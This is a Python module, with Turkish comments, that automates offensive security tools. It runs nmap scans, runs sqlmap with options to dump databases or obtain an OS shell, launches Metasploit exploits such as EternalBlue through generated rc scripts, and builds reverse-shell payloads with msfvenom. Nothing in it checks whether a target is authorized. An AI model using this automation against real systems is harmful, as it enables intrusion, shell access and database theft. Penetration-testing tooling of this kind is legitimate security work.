"""
Tool Orchestrator - External Security Tool Integration Module

Bu modül sqlmap, nmap, metasploit gibi popüler ofansif araçları
subprocess olarak yönetir ve sonuçlarını parse eder.
"""

import asyncio
import subprocess
import json
import re
import logging
from typing import Dict, List, Optional, Any
from pathlib import Path

from config import SQLMAP_CONFIG, NMAP_CONFIG, METASPLOIT_CONFIG


class ToolOrchestrator:
    """Harici güvenlik araçlarını orkestra eden sınıf"""
    
    def __init__(self):
        self.logger = logging.getLogger(self.__class__.__name__)
        self._check_tools()
    
    def _check_tools(self):
        """Gerekli araçların sistemde olup olmadığını kontrol et"""
        tools = {
            "nmap": NMAP_CONFIG["executable"],
            "sqlmap": SQLMAP_CONFIG["executable"],
        }
        
        for tool_name, tool_path in tools.items():
            if not self._is_tool_available(tool_path):
                self.logger.warning(f"⚠️  {tool_name} bulunamadı: {tool_path}")
    
    def _is_tool_available(self, tool: str) -> bool:
        """Aracın sistemde kurulu olup olmadığını kontrol et"""
        try:
            subprocess.run(
                ["which", tool],
                capture_output=True,
                check=True,
                timeout=5
            )
            return True
        except (subprocess.CalledProcessError, subprocess.TimeoutExpired, FileNotFoundError):
            return False
    
    # ========================================================================
    # NMAP İNTEGRASYONU
    # ========================================================================
    
    async def run_nmap(
        self,
        target: str,
        scan_type: str = "default",
        custom_args: Optional[List[str]] = None
    ) -> Dict[str, Any]:
        """
        Nmap taraması çalıştır
        
        Args:
            target: Hedef IP veya domain
            scan_type: default, aggressive, stealth
            custom_args: Özel nmap argümanları
            
        Returns:
            Tarama sonuçları
        """
        self.logger.info(f"🔍 Nmap taraması başlatılıyor: {target}")
        
        # Scan tipine göre argümanları belirle
        scan_args = {
            "default": NMAP_CONFIG["default_scan"].split(),
            "aggressive": NMAP_CONFIG["aggressive_scan"].split(),
            "stealth": NMAP_CONFIG["stealth_scan"].split(),
        }
        
        args = custom_args or scan_args.get(scan_type, scan_args["default"])
        
        # Nmap komutunu oluştur
        cmd = [
            NMAP_CONFIG["executable"],
            *args,
            "-oX", "-",  # XML output
            target
        ]
        
        try:
            # Async subprocess çalıştır
            process = await asyncio.create_subprocess_exec(
                *cmd,
                stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.PIPE
            )
            
            stdout, stderr = await asyncio.wait_for(
                process.communicate(),
                timeout=300  # 5 dakika timeout
            )
            
            if process.returncode != 0:
                self.logger.error(f"Nmap hatası: {stderr.decode()}")
                return {"error": stderr.decode(), "success": False}
            
            # XML çıktısını parse et
            results = self._parse_nmap_xml(stdout.decode())
            self.logger.info(f"✅ Nmap taraması tamamlandı")
            
            return {
                "success": True,
                "target": target,
                "scan_type": scan_type,
                **results
            }
            
        except asyncio.TimeoutError:
            self.logger.error("Nmap taraması zaman aşımına uğradı")
            return {"error": "Timeout", "success": False}
        except Exception as e:
            self.logger.error(f"Nmap çalıştırma hatası: {e}")
            return {"error": str(e), "success": False}
    
    def _parse_nmap_xml(self, xml_output: str) -> Dict[str, Any]:
        """Nmap XML çıktısını parse et"""
        # Basit regex-based parsing (production'da xml.etree kullanılmalı)
        results = {
            "open_ports": [],
            "services": {},
            "os_detection": None,
            "vulnerabilities": []
        }
        
        # Port ve servis bilgilerini çıkar
        port_pattern = r'portid="(\d+)".*?state="open".*?service name="([^"]*)"'
        matches = re.findall(port_pattern, xml_output, re.DOTALL)
        
        for port, service in matches:
            results["open_ports"].append(int(port))
            results["services"][port] = service
        
        # OS detection
        os_match = re.search(r'<osmatch name="([^"]+)"', xml_output)
        if os_match:
            results["os_detection"] = os_match.group(1)
        
        return results
    
    # ========================================================================
    # SQLMAP İNTEGRASYONU
    # ========================================================================
    
    async def run_sqlmap(
        self,
        target_url: str,
        scan_only: bool = False,
        dump: bool = False,
        os_shell: bool = False,
        **kwargs
    ) -> Dict[str, Any]:
        """
        SQLMap çalıştır
        
        Args:
            target_url: Hedef URL
            scan_only: Sadece zafiyet tespiti yap
            dump: Veritabanını dump et
            os_shell: OS shell elde etmeye çalış
            **kwargs: Ek sqlmap parametreleri
            
        Returns:
            SQLMap sonuçları
        """
        self.logger.info(f"💉 SQLMap başlatılıyor: {target_url}")
        
        # SQLMap komutunu oluştur
        cmd = [
            SQLMAP_CONFIG["executable"],
            "-u", target_url,
            "--batch",  # Otomatik mod
            f"--level={SQLMAP_CONFIG['default_options']['level']}",
            f"--risk={SQLMAP_CONFIG['default_options']['risk']}",
            f"--threads={SQLMAP_CONFIG['default_options']['threads']}",
        ]
        
        # Mod seçenekleri
        if not scan_only:
            if dump and SQLMAP_CONFIG["auto_dump"]:
                cmd.extend(["--dump", "--exclude-sysdbs"])
            
            if os_shell and SQLMAP_CONFIG["auto_os_shell"]:
                cmd.append("--os-shell")
        
        # JSON output
        cmd.append("--output-dir=/tmp/sqlmap")
        
        try:
            process = await asyncio.create_subprocess_exec(
                *cmd,
                stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.PIPE
            )
            
            stdout, stderr = await asyncio.wait_for(
                process.communicate(),
                timeout=600  # 10 dakika
            )
            
            output = stdout.decode()
            
            # Sonuçları parse et
            results = self._parse_sqlmap_output(output)
            
            if results.get("vulnerable"):
                self.logger.warning(f"🚨 SQLi zafiyeti tespit edildi!")
            else:
                self.logger.info("✅ SQLi zafiyeti bulunamadı")
            
            return {
                "success": True,
                "target": target_url,
                **results
            }
            
        except asyncio.TimeoutError:
            self.logger.error("SQLMap zaman aşımına uğradı")
            return {"error": "Timeout", "success": False}
        except Exception as e:
            self.logger.error(f"SQLMap hatası: {e}")
            return {"error": str(e), "success": False}
    
    def _parse_sqlmap_output(self, output: str) -> Dict[str, Any]:
        """SQLMap çıktısını parse et"""
        results = {
            "vulnerable": False,
            "injection_type": None,
            "parameter": None,
            "dbms": None,
            "dumped_data": {},
        }
        
        # Zafiyet kontrolü
        if "is vulnerable" in output.lower():
            results["vulnerable"] = True
        
        # Injection tipi
        injection_match = re.search(r"Type:\s+(\w+)", output)
        if injection_match:
            results["injection_type"] = injection_match.group(1)
        
        # Parametre
        param_match = re.search(r"Parameter:\s+([^\s]+)", output)
        if param_match:
            results["parameter"] = param_match.group(1)
        
        # DBMS
        dbms_match = re.search(r"back-end DBMS:\s+([^\n]+)", output)
        if dbms_match:
            results["dbms"] = dbms_match.group(1).strip()
        
        return results
    
    # ========================================================================
    # METASPLOIT İNTEGRASYONU
    # ========================================================================
    
    async def run_metasploit_module(
        self,
        module_path: str,
        options: Dict[str, str],
        payload: Optional[str] = None
    ) -> Dict[str, Any]:
        """
        Metasploit modülü çalıştır (msfconsole rc file kullanarak)
        
        Args:
            module_path: Exploit modül path (örn: exploit/windows/smb/ms17_010_eternalblue)
            options: Modül seçenekleri (RHOSTS, LHOST vb.)
            payload: Kullanılacak payload (örn: windows/x64/meterpreter/reverse_tcp)
            
        Returns:
            Metasploit sonuçları
        """
        self.logger.info(f"🎯 Metasploit modülü çalıştırılıyor: {module_path}")
        
        # RC dosyası oluştur (komut script'i)
        rc_content = [
            f"use {module_path}",
        ]
        
        # Seçenekleri ekle
        for key, value in options.items():
            rc_content.append(f"set {key} {value}")
        
        # Payload
        if payload:
            rc_content.append(f"set PAYLOAD {payload}")
        
        rc_content.extend([
            "check",  # Zafiyet var mı kontrol et
            "exploit -z",  # Background'da çalıştır
            "exit"
        ])
        
        # Geçici RC dosyası oluştur
        rc_file = Path("/tmp/msf_rc_script.rc")
        rc_file.write_text("\n".join(rc_content))
        
        try:
            cmd = ["msfconsole", "-q", "-r", str(rc_file)]
            
            process = await asyncio.create_subprocess_exec(
                *cmd,
                stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.PIPE
            )
            
            stdout, stderr = await asyncio.wait_for(
                process.communicate(),
                timeout=600
            )
            
            output = stdout.decode()
            
            # Parse sonuçlar
            results = self._parse_metasploit_output(output)
            
            self.logger.info("✅ Metasploit modülü tamamlandı")
            
            return {
                "success": True,
                "module": module_path,
                **results
            }
            
        except Exception as e:
            self.logger.error(f"Metasploit hatası: {e}")
            return {"error": str(e), "success": False}
        finally:
            # RC dosyasını temizle
            if rc_file.exists():
                rc_file.unlink()
    
    def _parse_metasploit_output(self, output: str) -> Dict[str, Any]:
        """Metasploit çıktısını parse et"""
        results = {
            "session_opened": False,
            "session_id": None,
            "exploit_completed": False,
        }
        
        # Session açıldı mı?
        session_match = re.search(r"Session (\d+) opened", output)
        if session_match:
            results["session_opened"] = True
            results["session_id"] = int(session_match.group(1))
        
        # Exploit başarılı mı?
        if "Exploit completed" in output:
            results["exploit_completed"] = True
        
        return results
    
    # ========================================================================
    # MSFVENOM - PAYLOAD OLUŞTURMA
    # ========================================================================
    
    async def generate_payload(
        self,
        payload_type: str,
        lhost: str,
        lport: int,
        format: str = "raw",
        output_file: Optional[Path] = None
    ) -> Dict[str, Any]:
        """
        Msfvenom ile payload oluştur
        
        Args:
            payload_type: Payload tipi (örn: windows/x64/meterpreter/reverse_tcp)
            lhost: Dinleme IP adresi
            lport: Dinleme portu
            format: Çıktı formatı (exe, dll, elf, raw, python, vb.)
            output_file: Kaydedilecek dosya yolu
            
        Returns:
            Oluşturulan payload bilgileri
        """
        self.logger.info(f"🛠️  Payload oluşturuluyor: {payload_type}")
        
        cmd = [
            METASPLOIT_CONFIG["msfvenom_path"],
            "-p", payload_type,
            f"LHOST={lhost}",
            f"LPORT={lport}",
            "-f", format,
        ]
        
        if output_file:
            cmd.extend(["-o", str(output_file)])
        
        try:
            process = await asyncio.create_subprocess_exec(
                *cmd,
                stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.PIPE
            )
            
            stdout, stderr = await asyncio.wait_for(
                process.communicate(),
                timeout=60
            )
            
            if process.returncode != 0:
                return {
                    "success": False,
                    "error": stderr.decode()
                }
            
            self.logger.info("✅ Payload oluşturuldu")
            
            return {
                "success": True,
                "payload_type": payload_type,
                "format": format,
                "output_file": str(output_file) if output_file else None,
                "payload_data": stdout.decode() if not output_file else None
            }
            
        except Exception as e:
            self.logger.error(f"Payload oluşturma hatası: {e}")
            return {"success": False, "error": str(e)}
